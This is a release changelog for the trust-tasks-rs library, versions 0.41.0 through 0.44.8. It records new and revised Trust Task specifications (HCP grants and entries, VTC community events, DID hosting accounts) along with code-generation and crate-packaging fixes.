  hcp/grants/renew/0.1 issues a new access token under a grant the client
  names, signed by its own key in place of a refresh token (HCP 13.4, 13.6),
  with distinct grantRevoked, grantExpired and renewalLapsed refusals.

  hcp/grants/request/0.2 adds the election outcome (persistent, declined,
  none) to the response and holds a persistent request until it is elected.
  Questions 72 and 73 added; 24 and 25 updated. Libraries regenerated.



## [0.44.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.7...trust-tasks-rs-v0.44.8) — 2026-12-03


### Added

- **hcp**: Track HCP 2.0-draft-3 at 324c4ee: a purpose on every write, and the completion-only result ([#1492](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1492))

HCP moved on since b790561 (loyalagents/hcp-spec PR #49). Create, revise and
  withdraw now name a purpose approved by the covering grant (6.1.5.2), and a
  committed write or non-dry-run import whose ordinary result can no longer be
  released answers the completion-only result (5.6).

  - hcp/entries/create 0.2, revise 0.3, withdraw 0.3: purpose REQUIRED; the
    response gains completion beside the ordinary result, exactly one present.
  - hcp/import 0.2: completion as an alternative to outcomes.
  - hcp/_shared common: CompletionResult, mapped to completion-result.json.
  - Every carried spec's carries.reference moves to 324c4ee; the drift map
    compares our entry with the first alternative of HCP's result unions.
  - Questions 70 (a Management Client's write and its covering grant) and 71
    (no replay of a content-bearing write result after its useUntil).
  - Stale references to the superseded versions fixed; libraries regenerated.



## [0.44.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.6...trust-tasks-rs-v0.44.7) — 2026-12-03


### Specifications

- **hcp**: A listed grant names the request it was approved from ([#1487](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1487))

* spec(hcp): a listed grant names the request it was approved from

  The shared HCP Grant gains an optional requestThreadId: the threadId of the
  hcp/grants/request that produced the grant, which its consent request names
  as parentThreadId. A Management Client can then match an approval to its
  grant exactly where two approvals for one client overlap, from
  hcp/grants/list and hcp/grants/read-own. Absent for a grant issued from no
  held request. Additive (an optional member on a released draft schema). HCP's
  grant has no such member, so the drift allowlist records it, proposed to the
  HCP editors as question 63 ([#1485](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1485)).

- **hcp**: Carry an export or import too large for one document in chunks ([#1486](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1486))

hcp/export bounds its response at 14 MiB and hcp/import its request at 16 MiB,
  but the transports the hcp/* family uses carry far less in one message: a
  mediator commonly accepts 1 MiB per message, every layer of encoding included,
  and a REST receiver less. A whole-context export or import over that ceiling is
  refused, often by an intermediary that tells neither party why.

  Six tasks move the same export or import in chunks, reusing the backup
  family's chunkedTrustTask algorithm and its shared definitions unchanged
  (manifest, 256 KiB chunk bound, 4096-chunk bound, pull retrieval, resume,
  sliding expiry under a ceiling):

  - hcp/export/initiate stages the HCP export document and answers a signed
    ChunkedDescriptor; context.exported is recorded here, once.
  - hcp/import/initiate commits the upload's digest, size, manifest and the
    import's dryRun and categoryMap before any chunk moves.
  - hcp/transfer/put-chunk and hcp/transfer/get-chunk move the chunks.
  - hcp/import/finalize assembles, verifies, runs the import exactly as
    hcp/import/0.1 does, and stages its result (one outcome per entry) for
    retrieval in turn.
  - hcp/transfer/end discards a transfer at once.

  A transfer is bound to the Management Client VID that opened it; no later
  task carries an access token; a transfer ends when the authority that opened
  it does; staged bytes are never backed up and a hard delete ends every
  transfer holding the erased entry. hcp/export/0.1 and hcp/import/0.1 are
  unchanged and stay the tasks for a context that fits one document; question
  33 records the carriage.



## [0.44.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.5...trust-tasks-rs-v0.44.6) — 2026-12-02


### Specifications

- **rooms**: A relayed epoch floor carries the room's authority for it ([#1477](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1477))

rooms/epoch/chain 0.3 serves the room's epoch floor with the signed
  rooms/epoch/prune request that set it (EpochFloorAuthority), and
  rooms/keys/chain 0.3 and rooms/keys/backfill 0.3 raise a key holder's floor
  only on a floor whose authority verifies: the prune request proven by its
  issuer, its presentation conferring admin at the room's scope. A floor
  without it — a host's or a member's word — is a bare assertion and raises
  nothing; a key holder still stores no rung at or below the floor it holds.



## [0.44.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.4...trust-tasks-rs-v0.44.5) — 2026-12-02


### Specifications

- **hcp**: A Management Client's get entry names no purpose (hcp/entries/get 0.3) ([#1473](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1473))

hcp/entries/get 0.3 takes purpose out of the schema's required. A request
  that carries accessToken still must state it, and one that does not is
  refused with malformedRequest; that rule is declared in uncheckedRules and
  stated in prose, as question 6's ref/entryId rule is. A Management Client's
  request, which carries no token (question 56), may omit it: the person reads
  their own entry under no grant and has no grant-approved purpose to name.
  Where present it is recorded on the context.read event, unchecked.

  HCP 5.2.2 lists purpose as required and defines it as one the grant
  approved, which a read under no grant cannot satisfy; question 60 records
  the assumption for the HCP editors. 0.2 left a Management Client only an
  invented purpose code to send. 0.2 is superseded; the HCP drift map follows
  0.3, and the drift allowlist names the required-ness difference (Q60).



## [0.44.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.3...trust-tasks-rs-v0.44.4) — 2026-12-01


### Specifications

- **hcp**: A Management Client reads, revises and withdraws an entry without a token ([#1468](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1468))

hcp/entries/{get,revise,withdraw} 0.2 make accessToken OPTIONAL. A request
  without it is the Management Client's: DID-proven by the REQUIRED request
  proof from the issuer the Authorizing Principal enrolled (HCP 3.2.3), naming
  the entry by entryId (a ref exists only under a grant), refused with
  permissionDenied for any other issuer. With a token, nothing changes.

  No HCP operation issues a Management Client token, so under 0.1 a Management
  Client could not read, correct or withdraw an entry at all. This applies
  question 56's existing assumption, already taken for hcp/entries/create and
  the governance tasks, to these three; QUESTIONS.md records the widening.

  0.1 required accessToken and is released, so the change is a new version;
  0.1 is now superseded. The HCP drift map follows the current versions.



## [0.44.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.2...trust-tasks-rs-v0.44.3) — 2026-12-01


## [0.44.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.1...trust-tasks-rs-v0.44.2) — 2026-11-30


### Fixed

- **rs,build**: Read each anyOf object branch from its own copy of the value ([#1421](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1421))

* fix(rs,build): read each anyOf object branch from its own copy of the value

  typify renders an anyOf of object branches it cannot prove mutually
  exclusive as a struct of #[serde(flatten)] Option<Branch> fields. serde's
  derived Deserialize reads flattened fields from one buffer, and a
  flattened struct takes the members it recognises out of it before it
  knows whether it will succeed, so a failed first branch took the members
  it shares with the next one and that one failed too. hcp/entries/{create,
  get,revise,query} 0.1's entry (Disclosure or Entry) read a whole Entry as
  an empty struct and wrote it back as {}; a value matching no branch read
  as the same empty struct.

  trust-tasks-build now replaces the derived Deserialize of exactly that
  shape with one that reads the value once and each branch from its own
  copy, and refuses a value no branch reads. The struct, its fields,
  Serialize and the builder are unchanged. Regenerates the four affected
  hcp modules; the TypeScript, Go and Dart generators keep the JSON as
  received and are unaffected.



### Specifications

- **hcp**: Standing.confirmed follows the confirmation record, never person-declared alone ([#1422](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1422))

* spec(hcp): standing.confirmed follows the confirmation record, not person-declared

  HCP 2.0-draft-3 7.4 sets a disclosure's standing.confirmed to true only
  "where the most recent confirmation record on the version disclosed is
  confirmed" (3.8), and 3.8 says consumers "MUST determine standing from
  assurance and confirmation records, not from declarationType alone". HCP's
  own 9.4.2 example discloses a person-declared, authenticated entry with
  confirmed: false.

  The hcp/entries/query and hcp/entries/get examples showed confirmed: true
  for person-declared entries with no confirmation record. Show them as
  confirmed: false, and say in the Response prose when confirmed is true.
  The Disclosure schema already carried 7.4's rule; no schema changes, so
  the generated libraries do not change.



## [0.44.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.44.0...trust-tasks-rs-v0.44.1) — 2026-11-29


### Added

- **rs,ts,go,dart**: Let a handler keep its response out of the replay record ([#1423](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1423))

* feat(rs,ts,go,dart): let a handler keep its response out of the replay record

  A handler can now withhold its response from the SPEC §7.2 item 11
  record. The id stays recorded as executed, so a duplicate is never
  executed twice; only the response body is not stored. A duplicate of
  such a document is handed back to the handler as a re-delivery, with an
  explicit signal, instead of being answered from a stored response. This
  is what hcp/grants/request 0.1 needs: the provider keeps the access
  token in no record and answers a re-delivered request with a newly
  issued token. Opt-in per response; nothing changes for other handlers.

  - Rust: Delivery::current() in the handler (withhold_response,
    is_redelivery); ReplayGuard::record_withheld (default: record no
    response); ReplayVerdict::Withheld.
  - TypeScript: parties.delivery (withholdResponse, redelivery);
    optional ReplayGuard.recordWithheld; duplicate verdict withheld flag.
  - Go: trusttasks.DeliveryFrom(ctx) (WithholdResponse, Redelivery);
    optional WithholdingReplayGuard; ReplayVerdict.Withheld.
  - Dart: Delivery.current, a zone value (withholdResponse,
    isRedelivery); optional WithholdingReplayGuard; Duplicate.withheld.

  A guard without the new method stores no response either and absorbs
  the duplicate in silence. Shared vectors in
  fixtures/consume/withheld-response.json; docs/runtime-parity.md row.



## [0.44.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.43.0...trust-tasks-rs-v0.44.0) — 2026-11-28


### Added

- **rs**: No prebuilt modules for the vtc and vta families ([#1416](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1416))

Every vtc/* and vta/* version leaves trust-tasks-rs/prebuilt-modules.txt
  (704 of 1507): the first Rust removal batch of consumer-side generation's
  milestone 5. trust-tasks-rs packaged to 9.89 MiB, about 12 KB under the
  9.9 MiB guard for crates.io's 10 MiB upload limit, and any change to a
  family that keeps prebuilt modules grows it.

  Removes the vtc and vta features and every module under
  trust_tasks_rs::specs::{vtc,vta}, and their schema_index entries. Those
  families are implemented only by Verifiable Trust Infrastructure, which
  generates its own with trust-tasks-build; no other dependant enables
  them. Migration: trust-tasks add <slug>/<M.N> and trust-tasks-build.
  TypeScript, Go and Dart are unchanged.

  The package is 5.36 MiB (was 9.89 MiB). Tests that used vtc/vta
  modules as specimens now use still-prebuilt ones of the same shape.

- **vtc/events**: Check-in, tickets, guests, attendance, event identity (phase 4) ([#1413](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1413))

VTI-EVT-140 - 186 (trustoverip/dtgwg-vti-spec#130).

  - _shared/0.3: the 0.2 shapes plus EventIdentity, EventGuestAdmission,
    EventSelfCheckIn, EventRegistrantKind, EventCheckInMethod,
    EventDoorChallengeValue, EventCheckIn, EventAttendanceTally; the Event
    gains identity, guests, tickets, countsAttendance, attendanceBadge;
    the Calendar gains selfCheckIn and countsAttendance; an invitation
    link may be forGuests.
  - 0.3 of create (identity, with noKeyHolder / keyHolderUnavailable,
    badgeNotFound), update, show, list, publish, cancel; 0.2 of
    calendars/create, update, list; invitations/links/create 0.2
    (forGuests, guestsNotAdmitted).
  - New 0.1: checkin/challenge, checkin/record, checkin/list,
    tickets/show, attendance/show, guests/register, guests/withdraw.
  - groups/_shared/0.1 RuleCondition: eventsAttended appended to the
    fact enum, with optional calendarId and withinDays (additive).

  New versions are consumer-side only (no prebuilt Rust module, #1411).
  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vta**: Vta/hosting-account/get/0.1 — a VTA's principal reads its self-registered hosting account ([#1410](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1410))

A VTA that self-registered its DID with a third-party DID hosting service
  (did-management/account/register) keeps the account alive itself; this task
  carries what it knows about that account — the host's lifecycle state and
  dates as last reported, renewal time, the last expiry notice, the last error
  reaching the host — to the principal that can act on it. refresh reads the
  account from the host with account/status (no activity); it never renews.

  Bindings regenerated (Rust, TS, Go, Dart).

- **rs**: New spec families get no prebuilt module ([#1411](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1411))

trust-tasks-rs packaged to 9.93 MiB with the vta/calendar family ([#1409](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1409)),
  past the 9.9 MiB guard below crates.io's 10 MiB upload limit. Nearly all of
  the crate is the prebuilt specification tree, deprecated since milestone 5
  of docs/design/consumer-side-generation.md.

  The Rust prebuilt tree is now frozen: trust-tasks-codegen prebuilds a
  version only if trust-tasks-rs/prebuilt-modules.txt lists it (exactly what
  main prebuilt on 2026-11-28) or its family is the framework's own. A later
  version is consumer-side only in Rust - an application generates it with
  trust-tasks-build - and trust_tasks_rs::schema_index answers None for it.
  TypeScript, Go and Dart still generate every version. Nothing prebuilt is
  removed.

  The list only shrinks: check-prebuilt-list (in the spec lifecycle job)
  fails a change that adds a line. check-bindings reads the list on its own,
  accepts a missing Rust module for an unlisted version, fails a module for
  one, and now compares the TS, Go and Dart schemas whether or not Rust has
  a module. spec_feature_manifest gives a family with no listed version no
  feature. The list is left out of the .crate.

- **vtc/events**: Publish/cancel 0.2, withdraw by presentation, invitation revoke ([#1407](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1407))

Closes three gaps OpenVTC VTI's phase-2 implementation reported
  (OpenVTC/verifiable-trust-infrastructure#2846):

  - vtc/events/publish/0.2 and cancel/0.2 answer the _shared/0.2 Event
    (invite mode, membersMayInvite, audience.partners), as create/update
    0.2 do; their requests are 0.1's.
  - registrations/withdraw/0.2 gains an optional presentation, in place
    (an additive optional member): a partner community's member withdraws
    the registration they made as one (VTI-EVT-037, VTI-EVT-135), verified
    as register/0.2 verifies it.
  - vtc/events/invitations/revoke/0.1: a host revokes an invitation
    (VTI-EVT-103); its notification is withdrawn, it no longer puts the
    member in the audience, and a registration the member made stands.
    Codes: invitationNotFound, alreadyRevoked.

  Stale references to cancel/0.1 rewritten. Bindings regenerated for
  Rust, TypeScript, Go and Dart.

- **did-management/account**: Self-registration of hosted DIDs, with invites, liveness and expiry notices ([#1405](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1405))

* feat(did-management/account): self-registration of hosted DIDs, with invites, liveness and expiry notices

  Adds the did-management/account family, for a party with no account on a
  DID hosting service (an agent that minted its own DID before it had
  anywhere to publish it):

  - account/register/0.1: register a self-certifying did:webvh. Identity
    comes from the log itself (the proof is checked against the document the
    log implies, never a network resolution); entitlement from an operator
    invite or a trust community's signed voucher.
  - account/renew/0.1, account/status/0.1: the holder keeps its account alive
    and reads where it stands in the inactivity lifecycle.
  - account/expiry-notice/0.1: the service warns the holder before its DIDs
    are disabled, at disablement, and before purge.
  - account/invite/{issue,list,revoke}/0.1: operator invites (token + claim
    code, single use, stored hashed).
  - server/info/0.2 (extends 0.1): publishes each domain's self-registration
    terms, which a registrant must read before minting, since the path is
    fixed into the DID.
  - did-management/_shared/0.4: HostingAccount and AccountInvite.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc/events**: Invitations, opt-outs, announcements (phase 2) ([#1406](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1406))

VTI Community Events phase 2 (VTI-EVT-100 - 135, dtgwg-vti-spec #126).

  New 0.1 tasks: invitations/send, invitations/list, invitations/respond,
  invitations/links/create, invitations/links/revoke,
  invitations/links/redeem, optouts/set, optouts/list,
  announcements/send, announcements/list.

  0.2 of create, update (invite: none | notify | expect,
  membersMayInvite, audience.partners, partnerInvalid), show and
  registrations/register (a partner member's MembershipPresentation),
  registrations/list (othersGoing in the roster view), and list,
  mine/list, registrations/withdraw, decide, remove (the 0.2 Event and
  Registration). _shared/0.2: EventInviteMode, EventInvitation(+Id,
  Inviter, Answer), EventInvitationLink(+Id), EventOptOut(+Scope),
  EventAnnouncement(+Id), MembershipPresentation, PartnerDid;
  Registration names a partner's member by registrantDid.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc/events**: Community events and calendars, phase 1 ([#1402](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1402))

* feat(vtc/events): community events and calendars, phase 1 (21 tasks)

  vtc/events/*/0.1, the VTI Community Events chapter (VTI-EVT-001 - 095,
  dtgwg-vti-spec #125): calendars (create, update, list), events (create,
  update, publish, cancel, delete, show, list), the member's own events
  (mine/list), access details released to registrants who are going
  (access/show), registrations (register, withdraw, list, decide, remove),
  hosts by appointment (appoint, remove, list), and reports.

  Time is JSCalendar's: local start, IANA time zone, duration. The roster
  setting (visible | hidden) is fixed at publish and recorded on each
  registration; register and withdraw answer the registrant's receipt.
  Reminder offsets are integer minutes; the community never sends a
  reminder itself (VTI-EVT-040).

  Bindings regenerated for Rust, TypeScript, Go and Dart.



### Specifications

- **vtc/events**: EventRef carries suggested reminders and the place summary ([#1415](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1415))

EventRef (_shared/0.2 and 0.3) gains two optional members, in place as a
  released version may: suggestedReminderMinutes and placeSummary. The
  member's VTA reads its events only through mine/list (VTI-CAL-011/021),
  so without them it cannot fire the hosts' suggested reminders
  (VTI-CAL-041) or put the coarse place in a titlesAndPlaces feed.
  mine/list/0.2 item 4 now says it carries them where the event has them.
  Never an address: placeSummary stays the coarse hint (VTI-EVT-062).



## [0.43.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.42.0...trust-tasks-rs-v0.43.0) — 2026-11-27


### Fixed

- **rs,go,dart**: Validate the payload as received on the typed consume paths ([#1398](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1398))

* test(rs): show generated payload types losing member presence on a round trip

  An optional array decodes [] as absent and re-encodes it absent; an
  optional nullable member decodes null as absent (acl/update 0.3's
  "label: null clears it" becomes "leave it unchanged"); an optional
  {"type": "null"} member is written back as null when absent. The
  trust-tasks-rs tests round-trip acl/show 0.3 and acl/update 0.3; the
  trust-tasks-build tests pin the field shapes on a fixture module. Both
  fail until the generator keeps presence.



## [0.42.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.6...trust-tasks-rs-v0.42.0) — 2026-11-27


### Added

- **hcp**: Add the hcp/* specifications, carrying the Human Context Protocol (HCP 2.0-draft-3) as Trust Tasks ([#1380](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1380))

* feat(hcp): carry HCP 2.0-draft-3 query, grant revoke and revocation notice as Trust Tasks

  Add the hcp/* protocol family (SPEC §9.4) with three draft 0.1 specs
  targeting framework 0.6.0, each carrying one Human Context Protocol
  2.0-draft-3 operation:

  - hcp/entries/query: Query (HCP 5.2.1). The HCP access token travels
    opaquely in `accessToken`; the result's `timestamp` is renamed
    `respondedAt`; `categories` gets a framework bound of 256.
  - hcp/grants/revoke: Revoke grant (HCP 6.2, 9.2), destructive and acting
    for the Authorizing Principal, with an empty response for HCP's 204.
  - hcp/grants/revoked: the revocation notice (HCP 6.2.3, 9.9). The SET
    claims map to the envelope, and an empty response carries RFC 8935's
    202. The notice is signed with a provider VID key that the provider's
    JWKS must also publish.

  HCP's invalid-token condition maps to the family code hcp:invalidToken.
  Shared shapes (common, context entry, disclosure, directive) live in
  specs/hcp/_shared/0.1. They were written from the CC BY 4.0 HCP text,
  with attribution, not copied from HCP's schema files. HCP's kebab-case
  enum values are allowlisted as external.



### Fixed

- **rs,build**: Keep absent, empty and null apart in generated payload types ([#1385](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1385))

* test(rs): show generated payload types losing member presence on a round trip

  An optional array decodes [] as absent and re-encodes it absent; an
  optional nullable member decodes null as absent (acl/update 0.3's
  "label: null clears it" becomes "leave it unchanged"); an optional
  {"type": "null"} member is written back as null when absent. The
  trust-tasks-rs tests round-trip acl/show 0.3 and acl/update 0.3; the
  trust-tasks-build tests pin the field shapes on a fixture module. Both
  fail until the generator keeps presence.



### Specifications

- **auth/oob**: DeviceEnrol: a client asks for scoped, long-lived access to a person's VTA, approved from their wallet ([#1386](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1386))

* spec(auth/oob): copy the versions deviceEnrol changes, unchanged

  _shared 0.1 to 0.2, request 0.2 to 0.3, claim 0.2 to 0.3, identify 0.1
  to 0.2, prove 0.3 to 0.4, grant 0.3 to 0.4, respond 0.3 to 0.4 and
  redeem 0.2 to 0.3, copied byte for byte so the next commit shows only
  what the new versions change. The copies still carry their old version
  numbers and $ids; this commit does not build on its own.

- **vtc/directory/query**: 0.2 answers the member's directory entry ([#1383](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1383))

* spec(vtc/directory/query): 0.2 answers the member's directory entry

  A caller that meets a member by their DID (the author of a record in a data
  room, the signer of a document) can read their projection with
  vtc/directory/query, but every other directory read is addressed by entry:
  the member's picture (images/get), their entry with shared groups
  (entries/show), and the card a member surface opens. Without the entry
  identifier such a caller can name the member but not show their picture or
  open their card.

  0.2 = 0.1 + a required `entryId` (directory-card `EntryId`) on every answer,
  never on a notFound or in a refusal's details. The notFound rule is now
  stated normatively: an answer is given only where the projection shows the
  caller the member's DID, to the member themselves, or to an administrator,
  so the identifier links the named DID only to an entry that caller could
  already open; Security & Privacy says so. Targets framework 0.6.0.

  All four libraries regenerated.



## [0.41.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.5...trust-tasks-rs-v0.41.6) — 2026-11-25


### Specifications

- **vtc/rooms/community**: An administrator sets a community room's record members ([#1373](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1373))

A community-owned room's profile is written by the community with its label
  and description only, so a room meant as a conversation started with no record
  members, and turning replies and reactions on took a member holding `curate`,
  which most of a community room's members do not hold. The community holds
  `admin` in every room it owns but had no task to set them.

  - create/0.6: optional `recordMembers`, written into the room's profile with
    its label and description; absent is none, as in 0.5. The response carries
    what was recorded.
  - update/0.5: optional `recordMembers` (the whole set) or
    `removeRecordMembers: true`, mutually exclusive; either re-writes the
    profile. Absent, the profile's record members are carried over as before.
  - get/0.6: optional `recordMembers`, as the community last wrote or read back
    the profile.
  - vtc/_shared/0.5: `RoomRecordMembers`, the constraints of
    `RoomProfile.recordMembers`.

  An administrator's surface may offer them as one choice (replies and
  reactions: kind, inReplyTo, writtenAt) and may start it on for a new room;
  the request it sends is still the administrator's explicit choice. Other
  draft specs now point at the new versions. All four libraries regenerated.



## [0.41.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.4...trust-tasks-rs-v0.41.5) — 2026-11-25


### Specifications

- **vta/dids**: A step-up hold is a next step, never an error (vta/dids next versions) ([#1360](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1360))

SPEC §8.6 requires a held task to be answered with trust-task-next-step,
  never an error response. Ruling 1 on trustoverip/dtgwg-trust-tasks-spec#36
  (reading (a)) confirmed that inline step-up delivery in an error response
  was not an intended exception. auth/step-up/approve-request/0.6, which this
  builds on, landed in #1362.

  - vta/dids create 1.2, keys/add 1.1, keys/retire 1.1, keys/revoke 1.1,
    keys/rotate 1.1, recover 1.2, update 1.1, upgrade 1.1: drop
    vta/dids:stepUpRequired. A request with a previewId that is held for a
    step-up is answered with a next step naming approve-response, its hint
    an approve-request/0.6 payload bound to the previewId as before. A
    request with no previewId is answered with a next step naming the task
    itself (continuation: proceed), its hint the dry-run #response carrying
    the stored preview. keys/rotate, recover and upgrade declare the maxItems
    their baselined request arrays lacked.

  Earlier versions stay published and are superseded by the new ones.
  Bindings regenerated for all four languages.



## [0.41.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.3...trust-tasks-rs-v0.41.4) — 2026-11-25


### Build & CI

- **codegen,rs**: Spell each shared $defs entry once in the prebuilt tree ([#1363](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1363))

trust-tasks-rs packaged to 9.79 MiB of crates.io's 10 MiB upload limit, and
  the `cargo package` job fails above 9.9 MiB, so new spec versions no longer
  fit. The largest duplication is the schema text: a shared schema (a family's
  _shared key-roles or device-binding schema, the framework's Ext, ...) is
  inlined into every version that references it, so the PAYLOAD_SCHEMA
  literals held ~9.7 MB of $defs entries of which 2.2 MB was distinct.

  trust-tasks-codegen now writes each $defs entry that two or more schema
  constants carry once, into src/specs/shared_defs.rs as a macro_rules!
  expanding to its string literal, and rewrites each literal into a concat! of
  the pieces naming it. concat! expands the macros at compile time, so every
  PAYLOAD_SCHEMA is the same &'static str, byte for byte (all 2775 compared
  against main); the rewrite reassembles each literal and compares it before
  replacing it. Type names, paths and constant values are unchanged, and
  trust_tasks_build::generate_module's output is untouched - the pass runs in
  trust-tasks-codegen after it.

  The .crate goes from 10,260,868 to 9,141,546 bytes (9.79 -> 8.72 MiB).

  It is Rust-only: no schema changes, only how one Rust constant is spelled,
  and the npm, Go and Dart packages have no upload limit near their size.
  check-bindings reads the Rust constants from source, so it now resolves the
  concat! and the shared_defs macros the way rustc does.



### Specifications

- **auth/step-up**: Approve-request 0.6 — a step-up hold is a next step, never an error ([#1362](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1362))

Implements ruling 1, reading (a), on trustoverip/dtgwg-trust-tasks-spec#36
  for the step-up request itself. Split out of #1360 so it can land while the
  trust-tasks-rs crate is near crates.io's upload limit.

  - `auth/step-up/approve-request/0.6` (`extends: "0.5"`): inline delivery is a
    `trust-task-next-step` whose `expects` entry names
    `auth/step-up/approve-response/0.7` and carries this payload as its `hint`;
    after approval is recorded the producer re-sends the operation
    (`continuation: resubmit`). Delivery in an error response is forbidden. The
    schema is unchanged.
  - The schema-bounds `accepts` baseline moves from 0.5 to 0.6: a version that
    extends 0.5 cannot narrow a bound, and `uniqueItems` over a three-value enum
    already caps it at 3.
  - `auth/oob/redeem/0.1` is `status: retired`, `supersededBy:
    auth/oob/redeem/0.2`.

  The new `vta/dids` versions from #1360 follow once the crate is smaller.
  Libraries regenerated.



## [0.41.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.2...trust-tasks-rs-v0.41.3) — 2026-11-25


### Specifications

- **credential-exchange/present**: 0.2 — OID4VP keyed vp_token, either Data Integrity nonce placement ([#1359](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1359))

`credential-exchange/present/0.2` settles the two readings #1358 found in 0.1.

  - `vp_token` is the OID4VP 1.0 DCQL response (§8.1): an object keyed by
    credential query `id`, each value an array of one or more presentations
    (SD-JWT-VC string or Data Integrity VP object). A bare SD-JWT-VC string is
    still accepted for compatibility; producers send the keyed form.
  - Data Integrity nonce and audience: a consumer MUST accept them as the holder
    proof's `challenge`/`domain` (OID4VP §14.1.2) or as the signed presentation's
    own `nonce`/`domain`; where both are stated they MUST agree, and a
    presentation stating neither is refused. Producers SHOULD use the proof's
    members. "The proof's `nonce`" in 0.1 was a wording slip for `challenge`.
  - Worked SD-JWT-VC and Data Integrity examples (the latter using
    `proof.challenge`/`proof.domain`).

  0.1 stays published and is superseded by 0.2 (the libraries deprecate it).

  `vtc/directory/card/present/0.1` takes the same placement rule in place: it is
  a draft whose wire shape does not change (only the presentation member's
  description), which SPEC §5.2 allows within a draft version, as #831 did for
  the same sentence.

  Prose links to present/0.1 in other specs move to 0.2 (fix-stale-references).
  Libraries regenerated.



## [0.41.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.1...trust-tasks-rs-v0.41.2) — 2026-11-24


### Specifications

- **vtc,vetting**: A community's correlation scope is directed or public, and its profile declares it ([#1356](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1356))

DTG Credentials Working Draft 0.7.0 makes a community's own correlation
  scope `directed` at minimum and `public` where the community is open to
  outsiders; it is no longer always `public`.

  - vtc/_shared/0.1 community: CommunityProfile and CommunityProfileView
    gain an optional `correlationScope` (`directed` | `public`), the
    `issuerScope` the community's credentials carry. Absent, implementations
    issue `public`, as before.
  - vtc/community/profile/update 0.1 accepts it (and refuses `pairwise`);
    profile/show 0.1 returns it through the shared view.
  - vetting/request 0.1, vtc/join-requests/decide 0.1, vtc/endorsements/issue
    0.1, vtc/vetting/vetters/grant 0.1, vtc/members/{credentials,rotate,renew}
    0.1, vtc/members/personhood/{assert 0.2,revoke 0.1} and the shared
    endorsement schema: the community-issued credential's `issuerScope` is
    `directed` or `public`, not `public` only.

  All changes are in place: an optional member and descriptions/prose on
  draft versions, which CONTRIBUTING-SPECS allows for a released version
  (check-published-schemas: additive only).



## [0.41.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.41.0...trust-tasks-rs-v0.41.1) — 2026-11-24


### Fixed

- **build,rs,ts,ts-gen,go,dart**: Keep the free-standing $defs a specification declares in the request schema constant ([#1353](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1353))

#1243 pruned every root $defs entry the request root does not reach. That also
  dropped definitions a specification declares for clients and references from
  nowhere, such as vtc/storage/credentials/set's SealedCredentialCleartext, which
  travels only inside a seal. VTI reads it, and the OpenAPI components its console
  uses, out of PAYLOAD_SCHEMA, and so stayed on trust-tasks-build 0.1.

  The request constant now also keeps each free-standing definition (one other
  than Response that no #/$defs/<name> reference anywhere in the schema names)
  and what it references. A shared definition spliced in from another document is
  always referenced, so it is still pruned when only the response uses it. The
  response document keeps only what it reaches.

  Applied in all seven generator copies and re-derived in check-bundles from
  defOrigins; regenerated, five specifications change in all four languages.



## [0.41.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.40.5...trust-tasks-rs-v0.41.0) — 2026-11-24


